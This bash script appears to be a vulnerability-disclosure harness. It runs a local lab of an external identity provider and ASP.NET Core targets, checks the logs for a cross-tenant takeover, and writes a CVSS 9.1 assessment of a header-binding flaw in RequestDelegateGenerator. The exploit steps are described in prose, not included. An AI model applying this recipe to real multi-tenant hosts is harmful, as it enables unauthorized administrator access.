#!/usr/bin/env bash
set -euo pipefail

ROOT="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
WORK="${RUNNER_TEMP:-/tmp}/rdg-asparameters-prn-external-idp"
EVIDENCE="${GITHUB_WORKSPACE:-$ROOT}/evidence-prn-external-idp"
rm -rf "$WORK" "$EVIDENCE"
mkdir -p "$WORK/target" "$WORK/provider" "$WORK/js" "$WORK/bin" "$EVIDENCE"

cp "$ROOT/Target.csproj" "$WORK/target/Target.csproj"
cp "$ROOT/TargetProgram.cs" "$WORK/target/Program.cs"
cp "$ROOT/Provider.csproj" "$WORK/provider/Provider.csproj"
cp "$ROOT/ProviderProgram.cs" "$WORK/provider/Program.cs"
cp "$ROOT/capture.mjs" "$WORK/js/capture.mjs"

# Chromium blocks port 6000 as an unsafe historical X11 port. Use 6100 for the isolated IdP.
sed -i 's/127\.0\.0\.1:6000/127.0.0.1:6100/g' "$WORK/js/capture.mjs"
sed -i 's/uri\.Port == 6000/uri.Port == 6100/g' "$WORK/provider/Program.cs"

openssl genpkey -algorithm RSA -pkeyopt rsa_keygen_bits:2048 -out "$WORK/idp-private.pem" >/dev/null 2>&1
openssl pkey -in "$WORK/idp-private.pem" -pubout -out "$WORK/idp-public.pem" >/dev/null 2>&1
sha256sum "$WORK/idp-private.pem" | awk '{print $1}' > "$EVIDENCE/idp-private-key.sha256"
cp "$WORK/idp-public.pem" "$EVIDENCE/idp-public.pem"
openssl pkey -pubin -in "$WORK/idp-public.pem" -outform DER | sha256sum | awk '{print $1}' > "$EVIDENCE/idp-public-key-spki.sha256"

(cd "$WORK" && dotnet --info > "$EVIDENCE/dotnet-info.txt")
(cd "$WORK/provider" && dotnet build Provider.csproj -c Release -o "$WORK/bin/provider" --nologo)
(cd "$WORK/target" && dotnet build Target.csproj -c Release -p:RdgEnabled=true -p:BaseIntermediateOutputPath=obj/generated/ -o "$WORK/bin/generated" --nologo)
(cd "$WORK/target" && dotnet build Target.csproj -c Release -p:RdgEnabled=false -p:BaseIntermediateOutputPath=obj/runtime/ -o "$WORK/bin/runtime" --nologo)

pids=()
cleanup() {
  for pid in "${pids[@]:-}"; do kill "$pid" 2>/dev/null || true; done
  wait 2>/dev/null || true
}
trap cleanup EXIT

IDP_PRIVATE_KEY="$WORK/idp-private.pem" \
ASPNETCORE_URLS="http://127.0.0.1:6100" \
dotnet "$WORK/bin/provider/Provider.dll" > "$EVIDENCE/provider.log" 2>&1 &
pids+=("$!")
echo "$!" > "$EVIDENCE/provider.pid"

start_target() {
  local build="$1" id="$2" port="$3" state_key="$4"
  INSTANCE_ID="$id" \
  STATE_KEY_BASE64="$state_key" \
  IDP_PUBLIC_KEY="$WORK/idp-public.pem" \
  IDP_BASE="http://127.0.0.1:6100" \
  ASPNETCORE_URLS="http://127.0.0.1:$port" \
  dotnet "$WORK/bin/$build/Target.dll" > "$EVIDENCE/$build-$id.log" 2>&1 &
  pids+=("$!")
  echo "$!" > "$EVIDENCE/$build-$id.pid"
}

start_target generated alpha 6200 "$(openssl rand -base64 32 | tr -d '\n')"
start_target generated beta 6300 "$(openssl rand -base64 32 | tr -d '\n')"
start_target runtime alpha 6400 "$(openssl rand -base64 32 | tr -d '\n')"
start_target runtime beta 6500 "$(openssl rand -base64 32 | tr -d '\n')"

wait_ready() {
  local url="$1" label="$2" ready=0
  for _ in $(seq 1 120); do
    if curl -fsS "$url" >/dev/null; then ready=1; break; fi
    sleep 1
  done
  if [[ "$ready" != 1 ]]; then
    echo "$label did not become ready" >&2
    return 1
  fi
}

wait_ready "http://127.0.0.1:6100/health" provider
wait_ready "http://127.0.0.1:6200/health" generated-alpha
wait_ready "http://127.0.0.1:6300/health" generated-beta
wait_ready "http://127.0.0.1:6400/health" runtime-alpha
wait_ready "http://127.0.0.1:6500/health" runtime-beta

cat "$EVIDENCE"/*.pid | sort -u | wc -l | grep -qx 5
curl -fsS "http://127.0.0.1:6100/health" > "$EVIDENCE/provider-health.json"
for port in 6200 6300 6400 6500; do curl -fsS "http://127.0.0.1:$port/health"; echo; done > "$EVIDENCE/initial-health.jsonl"

(
  cd "$WORK/js"
  npm init -y >/dev/null
  npm install --no-audit --no-fund playwright >/dev/null
  npx playwright install --with-deps chromium
  EVIDENCE_DIR="$EVIDENCE" node capture.mjs
)

# Product decision and external-authority controls.
grep -F 'PROVIDER_LOGIN email=external.user@outside.invalid' "$EVIDENCE/provider.log" >/dev/null
grep -F 'PROVIDER_ASSERTION_ISSUED email=external.user@outside.invalid client=rdg-alpha' "$EVIDENCE/provider.log" >/dev/null
grep -F 'PROVIDER_ASSERTION_ISSUED email=external.user@outside.invalid client=rdg-beta' "$EVIDENCE/provider.log" >/dev/null

grep -F 'FEDERATED_EDGE_ACCEPT mode=generated instance=alpha trusted=attacker-alpha client=platform-alpha email=external.user@outside.invalid' "$EVIDENCE/generated-alpha.log" >/dev/null
grep -F 'SSO_SESSION_ISSUED mode=generated instance=alpha trusted=attacker-alpha client=platform-alpha bound=platform-alpha email=external.user@outside.invalid' "$EVIDENCE/generated-alpha.log" >/dev/null
grep -F 'ADMIN_KEY_CREATED mode=generated instance=alpha tenant=platform-alpha key=alpha-admin-' "$EVIDENCE/generated-alpha.log" >/dev/null
grep -F 'SECURITY_MODE_CHANGED mode=generated instance=alpha tenant=platform-alpha session=persistent-service-key value=recovery-controls-disabled-alpha' "$EVIDENCE/generated-alpha.log" >/dev/null

grep -F 'FEDERATED_EDGE_ACCEPT mode=generated instance=beta trusted=attacker-beta client=platform-beta email=external.user@outside.invalid' "$EVIDENCE/generated-beta.log" >/dev/null
grep -F 'SSO_SESSION_ISSUED mode=generated instance=beta trusted=attacker-beta client=platform-beta bound=platform-beta email=external.user@outside.invalid' "$EVIDENCE/generated-beta.log" >/dev/null
grep -F 'SECURITY_MODE_CHANGED mode=generated instance=beta tenant=platform-beta session=persistent-service-key value=recovery-controls-disabled-beta' "$EVIDENCE/generated-beta.log" >/dev/null

grep -F 'SSO_SESSION_ISSUED mode=runtime instance=alpha trusted=attacker-alpha client=platform-alpha bound=attacker-alpha email=external.user@outside.invalid' "$EVIDENCE/runtime-alpha.log" >/dev/null
grep -F 'SSO_SESSION_ISSUED mode=runtime instance=beta trusted=attacker-beta client=platform-beta bound=attacker-beta email=external.user@outside.invalid' "$EVIDENCE/runtime-beta.log" >/dev/null
! grep -F 'ADMIN_KEY_CREATED mode=runtime' "$EVIDENCE/runtime-alpha.log" "$EVIDENCE/runtime-beta.log" >/dev/null
! grep -F 'SECURITY_MODE_CHANGED mode=runtime' "$EVIDENCE/runtime-alpha.log" "$EVIDENCE/runtime-beta.log" >/dev/null

# Two deliberate tamper controls must be rejected before generated endpoint binding.
[[ "$(grep -c 'FEDERATED_EDGE_REJECT mode=generated instance=alpha' "$EVIDENCE/generated-alpha.log")" -ge 2 ]]

jq -e '.alpha.callbackControls.victimStartStatus == 404 and .alpha.callbackControls.badStateStatus == 401 and .alpha.callbackControls.badAssertionStatus == 401' "$EVIDENCE/browser-observations.json" >/dev/null
jq -e '.alpha.victim == "platform-alpha" and .alpha.mode == "recovery-controls-disabled-alpha"' "$EVIDENCE/browser-observations.json" >/dev/null
jq -e '.beta.victim == "platform-beta" and .beta.mode == "recovery-controls-disabled-beta"' "$EVIDENCE/browser-observations.json" >/dev/null
jq -e '.crossControls.alphaOnBeta == 403 and .crossControls.betaOnAlpha == 403' "$EVIDENCE/browser-observations.json" >/dev/null
jq -e '.runtimeAlpha.health.victimKeyCount == 0 and .runtimeAlpha.health.victimMode == "recovery-controls-enforced"' "$EVIDENCE/browser-observations.json" >/dev/null
jq -e '.runtimeBeta.health.victimKeyCount == 0 and .runtimeBeta.health.victimMode == "recovery-controls-enforced"' "$EVIDENCE/browser-observations.json" >/dev/null

for png in 01-start.png 02-exploit.png 03-result.png; do
  test -s "$EVIDENCE/$png"
  file "$EVIDENCE/$png" | grep -F 'PNG image data' >/dev/null
done

cp "$ROOT/Target.csproj" "$ROOT/TargetProgram.cs" "$ROOT/Provider.csproj" "$ROOT/validate.sh" "$EVIDENCE/"
cp "$WORK/provider/Program.cs" "$EVIDENCE/ProviderProgram.cs"
cp "$WORK/js/capture.mjs" "$EVIDENCE/capture.mjs"

cat > "$EVIDENCE/assessment.txt" <<'ASSESSMENT'
RDG ASPARAMETERS PR:N EXTERNAL-IDENTITY DIFFERENTIAL — FINAL NATIVE VALIDATION

Product/runtime:
- Microsoft.AspNetCore.App 11.0.1
- .NET SDK 11.0.101
- Generated RequestDelegateGenerator compared with matched runtime RequestDelegateFactory
- Separate external identity-provider process with its own RSA private key
- Target applications receive only the provider public key

Starting attacker position:
- No target-application account, cookie, tenant role, operator key or prior session.
- The attacker controls an ordinary account at a separate external identity provider.
- The public relying-party flow issues signed state only for attacker-{instance}.
- No victim action occurs.

Validated controls:
- /sso/start/platform-{instance} returns HTTP 404; no platform state is issued.
- The provider signs external identity assertions in a separate process.
- Target middleware validates both relying-party state and provider assertion.
- Incoming X-Trusted-Tenant is overwritten after validation.
- Tampered state and tampered provider assertion each return HTTP 401.
- A generated own-tenant request remains in attacker-alpha and cannot create a platform key.

Generated result:
- RDG selects the property-target X-Client-Tenant value.
- The public callback binds platform-{instance}, issues a platform-scoped operations session,
  exposes the platform recovery master token and creates a persistent administrator key.
- A fresh key-only context re-enters the protected tenant and disables recovery controls.
- The same path succeeds in independent alpha and beta processes.
- Reciprocal cross-instance key use returns HTTP 403.

Matched runtime result:
- RequestDelegateFactory selects the constructor-target X-Trusted-Tenant value.
- The callback binds attacker-{instance}; the platform secret is absent, key creation is HTTP 403,
  victimKeyCount remains zero and protected platform state remains enforced.

Objective candidate:
- CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N = 9.1 Critical.
- Reach remains R4_MULTI_INSTANCE.
- The stronger score applies only to supported host designs with a public external-identity callback,
  conflicting positional-record metadata and tenant admission that grants sensitive tenant-scoped
  operations authority. The previously validated authenticated branch remains 8.1/R4.
- Production prevalence and a first-party Microsoft service manifestation remain unmeasured.
ASSESSMENT

cat > "$EVIDENCE/REALITY_QUALIFICATION.json" <<'REALITY'
{
  "version": "REALITY_QUALIFICATION_V3",
  "status": "COMPLETE",
  "combination_status": "SUPPORTED_BUT_CONDITIONAL",
  "combination_basis": "Exact supported ASP.NET Core source-library behavior in a public external-identity host fixture; production prevalence is unmeasured.",
  "deployment_prevalence": {
    "status": "SUPPORTED_BUT_UNQUANTIFIED",
    "evidence_kind": "AUTHORIZED_SOURCE_FIXTURE",
    "basis": "Current supported ASP.NET Core runtime, documented external-provider model and public Minimal API host APIs."
  },
  "primary_claim": {
    "claim_text": "In a public external-identity callback configuration, RDG selects the caller-controlled property header instead of the validated relying-party tenant header, yielding unauthenticated cross-tenant admission in the demonstrated host.",
    "reach_level": "R4_MULTI_INSTANCE",
    "cvss": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
    "score": 9.1
  },
  "attacker_access": "ORDINARY",
  "deployment": "SUPPORTED_NONDEFAULT",
  "input_acquisition": "DIRECTLY_DEMONSTRATED",
  "victim_interaction": "NONE",
  "observed_effect": "TARGET_PRODUCT_OBSERVED",
  "weakest_required_link": "host-uses-bound-tenant-for-sensitive-tenant-admission",
  "blocking_prerequisites": [
    "Public external-identity callback",
    "Conflicting constructor/property IFromHeaderMetadata on a positional AsParameters record",
    "RequestDelegateGenerator-enabled endpoint",
    "Security-sensitive use of the bound tenant value"
  ],
  "baseline_capability": "External identity can enter only attacker-{instance}; platform state cannot be issued.",
  "new_capability": "Platform-scoped session, recovery secret read, persistent administrator key and protected recovery-control modification.",
  "limits": [
    "Synthetic in-memory tenants, secrets and administrator state",
    "No first-party Microsoft service manifestation measured",
    "No R5 platform-wide propagation demonstrated"
  ]
}
REALITY
jq -e . "$EVIDENCE/REALITY_QUALIFICATION.json" >/dev/null

cat > "$EVIDENCE/source-provenance.txt" <<'SOURCES'
Primary program and platform references reviewed:
- Microsoft .NET Bounty Program: current supported .NET and ASP.NET Core versions are in scope; reports must demonstrate direct and demonstrable customer security impact.
- Microsoft Learn, External provider authentication in ASP.NET Core Identity: ASP.NET Core supports sign-in through external OAuth providers.
- ASP.NET Core authentication overview: remote handlers complete authentication through provider callback paths.
- FIRST CVSS v3.1 specification: PR:N applies where the attacker is unauthorized before exploitation.
- FIRST CVSS v3.1 user guide section 3.7: library scoring may use a reasonable worst-case implementation when assumptions are disclosed.
SOURCES

# Reproducer supplement contains source and runner, but no provider private key.
(
  cd "$EVIDENCE"
  zip -q external-idp-prn-reproducer.zip \
    Target.csproj TargetProgram.cs Provider.csproj ProviderProgram.cs capture.mjs validate.sh \
    idp-public.pem REALITY_QUALIFICATION.json assessment.txt source-provenance.txt
)

(
  cd "$EVIDENCE"
  find . -maxdepth 1 -type f ! -name SHA256SUMS -printf '%P\0' \
    | sort -z \
    | xargs -0 sha256sum > SHA256SUMS
  sha256sum -c SHA256SUMS >/dev/null
)

cat "$EVIDENCE/assessment.txt"
cat "$EVIDENCE/browser-observations.json"
cat "$EVIDENCE/REALITY_QUALIFICATION.json"
